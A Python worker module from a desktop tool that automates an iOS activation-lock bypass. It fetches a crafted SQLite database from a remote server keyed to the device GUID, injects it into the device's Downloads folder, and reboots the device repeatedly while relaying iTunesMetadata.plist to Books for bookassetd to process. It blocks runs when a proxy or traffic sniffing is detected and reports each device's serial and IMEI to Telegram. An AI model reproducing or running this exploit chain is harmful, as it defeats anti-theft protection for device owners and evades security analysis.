# core/worker.py
import shutil
from PyQt5.QtCore import QThread, pyqtSignal
import time, os, tempfile
from urllib.parse import quote_plus
from telegram.notifier import telegram_notifier
from security.monitor import security_monitor
from config import GET_SQLITE_URL

class ActivationWorker(QThread):
    progress_updated = pyqtSignal(int, str)
    activation_finished = pyqtSignal(bool, str)
    guid_extracted = pyqtSignal(str)
    
    def __init__(self, detector):
        super().__init__()
        self.detector = detector
        self.is_running = True
        self.extracted_guid = None
        
    def run(self):
        try:
            # Security check at start
            if security_monitor.check_api_sniffing() or security_monitor.check_proxy_usage():
                self.activation_finished.emit(False, "Security violation detected - Proxy usage not allowed")
                return
            
            # TODO:Check Activation Status
            # Check activation status
            self.progress_updated.emit(0, "Checking if Device is Activated...")
            if self.detector.is_device_status_activated_thread():
                print("🎉 Device is already ACTIVATED!")
                self.progress_updated.emit(100, "Device already activated")
                self.activation_finished.emit(True, "Device already activated")
                return
          
            # # PHASE 1: Extract GUID and UUID
            self.progress_updated.emit(0, "Starting GUID and UUID extraction...")
            success, guid_data = self.extract_guid()
            if not success:
                raise Exception("Failed to extract GUID/UUID after multiple attempts")           
            # # PHASE 2: Clean device folders
            self.progress_updated.emit(20, "Cleaning device folders...")
            self.clean_folders()

            # # PHASE 3: Download and inject SQLite file
            self.progress_updated.emit(50, "Injecting activation files...")
            success, message = self.download_and_transfer_sqlite_file(guid_data)     
            if not success:
                raise Exception(message)  
            
            # # PHASE 4: First reboot after SQLite injection
            # Según POC de Hana Kim: Después del reboot, debe aparecer iTunesMetadata.plist
            self.progress_updated.emit(55, "Rebooting after file injection...")
            self.reboot_and_wait(wait_time=10, timeout=60)

            # PHASE 5: Transfer plist for activation checking (1st time)
            # El archivo iTunesMetadata.plist debe aparecer en iTunes_Control/iTunes/
            # Lo copiamos a Books/ para que bookassetd lo procese
            self.progress_updated.emit(60, "Transferring activation plist (1/3)...")
            success,message = self.read_plist_and_transfer()
            if not success:
                print(f"⚠️ Warning on 1st plist transfer: {message}")
                # No lanzamos excepción aquí, puede que aún no esté listo
           
            # # PHASE 6: Second reboot to process plist
            # Después de este reboot, el archivo iTunesMetadata.plist desaparece
            # Esto es normal según el POC - el sistema lo procesa y elimina
            self.progress_updated.emit(65, "Rebooting to process activation (1/3)...")
            self.reboot_and_wait(wait_time=10, timeout=60)

            # # PHASE 7: Transfer plist again (2nd time)
            # El archivo debe reaparecer, lo copiamos nuevamente a Books/
            self.progress_updated.emit(70, "Transferring activation plist (2/3)...")
            success,message = self.read_plist_and_transfer()
            if not success:
                print(f"⚠️ Warning on 2nd plist transfer: {message}")
            
            # # PHASE 8: Third reboot
            # El archivo desaparece nuevamente después del procesamiento
            self.progress_updated.emit(75, "Rebooting to process activation (2/3)...")
            self.reboot_and_wait(wait_time=10, timeout=60)
            
            # # PHASE 9: Transfer plist final time (3rd time)
            # Última transferencia del plist para completar la activación
            self.progress_updated.emit(80, "Transferring activation plist (3/3)...")
            success,message = self.read_plist_and_transfer()
            if not success:
                print(f"⚠️ Warning on 3rd plist transfer: {message}")
            
            # # PHASE 10: Final reboot before checking
            self.progress_updated.emit(82, "Final reboot before activation check...")
            self.detector.reboot_device_thread(self.progress_updated)
            
            # Wait for device to reconnect after final reboot
            self.progress_updated.emit(84, "Waiting for device reconnection...")
            if not self.detector.wait_for_device_reconnect_thread(120, self.progress_updated, self):
                print("⚠️ Device did not reconnect properly, but continuing...")
            
            # Extra wait for system to stabilize
            self.wait_with_progress(20, 85, "Waiting for system to stabilize...")

            # # PHASE 11: SMART ACTIVATION CHECKING WITH RETRY LOGIC
            self.progress_updated.emit(87, "Checking device activation...")
            activation_status = self.smart_activation_check_with_retry()
              
            # # Show final result based on activation state
            if activation_status == "Activated":
                self.progress_updated.emit(100, "Activation complete!")
                
            #     # Send Telegram notification for success
                device_model = self.detector.model_value.text()
                serial_number = self.detector.serial_value.text()
                imei = self.detector.imei_value.text()
                
            #     # Send success notification via Telegram
                telegram_notifier.send_activation_success(device_model, serial_number, imei)
                
                self.activation_finished.emit(True, "Activation successful - Device Activated")
            elif activation_status == "Unactivated":
                self.progress_updated.emit(100, "Activation failed")
                
            #     # Send Telegram notification for failure
                device_model = self.detector.model_value.text()
                serial_number = self.detector.serial_value.text()
                imei = self.detector.imei_value.text()
                error_reason = "Device still shows as Unactivated after process completion"
                
                telegram_notifier.send_activation_failed(device_model, serial_number, imei, error_reason)
                
                self.activation_finished.emit(False, "Activation failed - device still Unactivated")
            else:
                self.progress_updated.emit(100, "Activation status unknown")
                
            #     # Send Telegram notification for unknown status
                device_model = self.detector.model_value.text()
                serial_number = self.detector.serial_value.text()
                imei = self.detector.imei_value.text()
                error_reason = f"Unknown activation status: {activation_status}"
                
                telegram_notifier.send_activation_failed(device_model, serial_number, imei, error_reason)
                
                self.activation_finished.emit(False, f"Activation status unknown: {activation_status}")
            
        except Exception as e:
            error_message = str(e)
            print(f"Activation error: {e}")
            self.activation_finished.emit(False, error_message)
        finally:
        # # Clean up folders even if activation failed
            try:
                self.progress_updated.emit(99, "🚀 Activate Device")
                self.clean_folders()
            except:
                pass

        #  # Send Telegram notification for error
            try:
                device_model = self.detector.model_value.text()
                serial_number = self.detector.serial_value.text()
                imei = self.detector.imei_value.text()
                
                telegram_notifier.send_activation_failed(device_model, serial_number, imei, error_message)
            except:
                pass

#   STEPS SUMMARY
    def extract_guid(self):
     # PHASE 1: Extract GUID and UUID using the proper method with multiple attempts
        if self.extracted_guid is not None:
            guid_data = self.extracted_guid
            return True, guid_data
        max_attempts = 4
            
        for attempt in range(max_attempts):
            progress_value = 5 + (attempt * 10)
                
            self.progress_updated.emit(progress_value, f"Extracting device identifiers (attempt {attempt + 1}/{max_attempts})...")
                
            result = self.detector.extract_guid_proper_method(progress_value, self.progress_updated)
                
            if result:
                # El resultado es una tupla (guid, uuid)
                guid, uuid_bl = result
                print(f"📋 SUCCESS: Extracted GUID: {guid}")
                print(f"📋 SUCCESS: Extracted UUID: {uuid_bl}")
                self.extracted_guid = result
                self.guid_extracted.emit(guid)
                                    
                return True, result
            else:
                if attempt < max_attempts - 1:
                    print(f"❌ GUID/UUID not found on attempt {attempt + 1}, rebooting...")                      
                else:
                    print("❌ FAILED: Could not extract GUID/UUID after multiple attempts")
                    return False, None             
    
    def clean_folders(self):
        print("🧹 Cleaning up device folders...")
        self.detector.cleanup_device_folders_thread()
   
    def download_and_transfer_file(self, file,destination_folder, download_url):
        temp_dir = tempfile.mkdtemp()
        local_file_path = os.path.join(temp_dir, file)
        try:
            if not self.detector.download_file_with_progress_thread(download_url, local_file_path, self.progress_updated):
                return False, f"Failed to download file: {file}"
            if not self.detector.transfer_file_thread(destination_folder,local_file_path, self.progress_updated):
                return False, "Failed transferring file to device"
            return True, "File transferred successfully"
        finally:       
        # Clean up temporary files
            shutil.rmtree(temp_dir, ignore_errors=True)  
    
    def download_and_transfer_sqlite_file(self, guid_data=None):     
        current_model = self.detector.model_value.text()
        
        # Extraer guid y uuid de la tupla
        guid, uuid_bl = guid_data
        
        # Codificar el modelo, GUID y UUID correctamente para URL
        encoded_model = quote_plus(current_model)
        encoded_guid = quote_plus(guid)
        encoded_uuid = quote_plus(uuid_bl)
        
        download_url = f"{GET_SQLITE_URL}{encoded_model}&guid={encoded_guid}&uuid={encoded_uuid}"
        print(f"📥 Downloading from URL: {download_url}")
        print(f"   Model: {current_model} → {encoded_model}")
        print(f"   GUID: {guid}")
        print(f"   UUID: {uuid_bl}")
                
        # Download file
        success, message = self.download_and_transfer_file("downloads.28.sqlitedb","Downloads", download_url)
        if not success:
            return False, message
        return True, "SQLite file injected successfully"
    
    def read_plist_and_transfer(self):
        success, message =self.detector.copy_file_from_device_to_device("iTunes_Control/iTunes/iTunesMetadata.plist","Books")
        if not success:
            return False, message
        return True, "Plist file transferred successfully"

# IT Should return "Activated" or "Unactivated" 
    def smart_activation_check_with_retry(self):
        print("🔄 Starting smart activation checking with retry logic...")
        max_retries = 3

        self.progress_updated.emit(88,"Starting activation process...")

        for retry in range(max_retries):
            self.progress_updated.emit(85 + (retry * 4), f"Checking activation status (attempt {retry + 1}/{max_retries})...")
            
            # Check activation status
            if self.detector.is_device_status_activated_thread():
                print(f"✅ Device activated on attempt {retry + 1}!")
                return "Activated"
            
            print(f"❌ Device still Unactivated, retry {retry + 1}/{max_retries}")
            
            if retry < max_retries - 1:  # Don't reboot on last attempt
                # Wait before reboot
                self.wait_with_progress(30, 85 + (retry * 4), "Waiting 30 seconds before retry reboot...")
                
                # Actually call the reboot method (was missing parentheses)
                print("🔄 Rebooting device for retry...")
                self.reboot_and_detect_connection()
                
                # Wait after reboot
                self.wait_with_progress(30, 85 + (retry * 4), "Waiting 30 seconds after retry reboot...")
        
        # If we get here, all retries failed
        print("❌ Max retries reached, device still Unactivated")
        return "Unactivated"      

# Utility methods
    def reboot_and_wait(self,wait_time=10,timeout=90):
        print("🔄 Rebooting device and waiting...")
        self.wait_with_progress(wait_time, 70, "Waiting 10 seconds before first reboot...")  
        self.reboot_and_detect_connection()    
        self.wait_with_progress(timeout, 70, f"Waiting {timeout} seconds after first reboot...")
 
    def wait_with_progress(self, wait_time, current_progress, message):
        try:
            self.progress_updated.emit(current_progress, message)
            
            for i in range(wait_time):
                if not self.is_running:
                    raise Exception("User cancelled during wait period")
                
                remaining = wait_time - i
                # Update progress every 10 seconds
                if i % 10 == 0:
                    self.progress_updated.emit(current_progress, f"{message} {remaining}s remaining...")
                
                time.sleep(1)  
            
        except Exception as e:
            print(f"⚠️ Wait interrupted: {e}")
            raise
  
    def reboot_and_detect_connection(self):
        if not self.detector.reboot_device_thread(self.progress_updated):
            return False, "Reboot failed"
        if not self.detector.wait_for_device_reconnect_thread(120, self.progress_updated, self):
            return False, "Device did not reconnect after reboot"
        return True, "Reboot and reconnect successful"     
    
    def stop(self):
        self.is_running = False
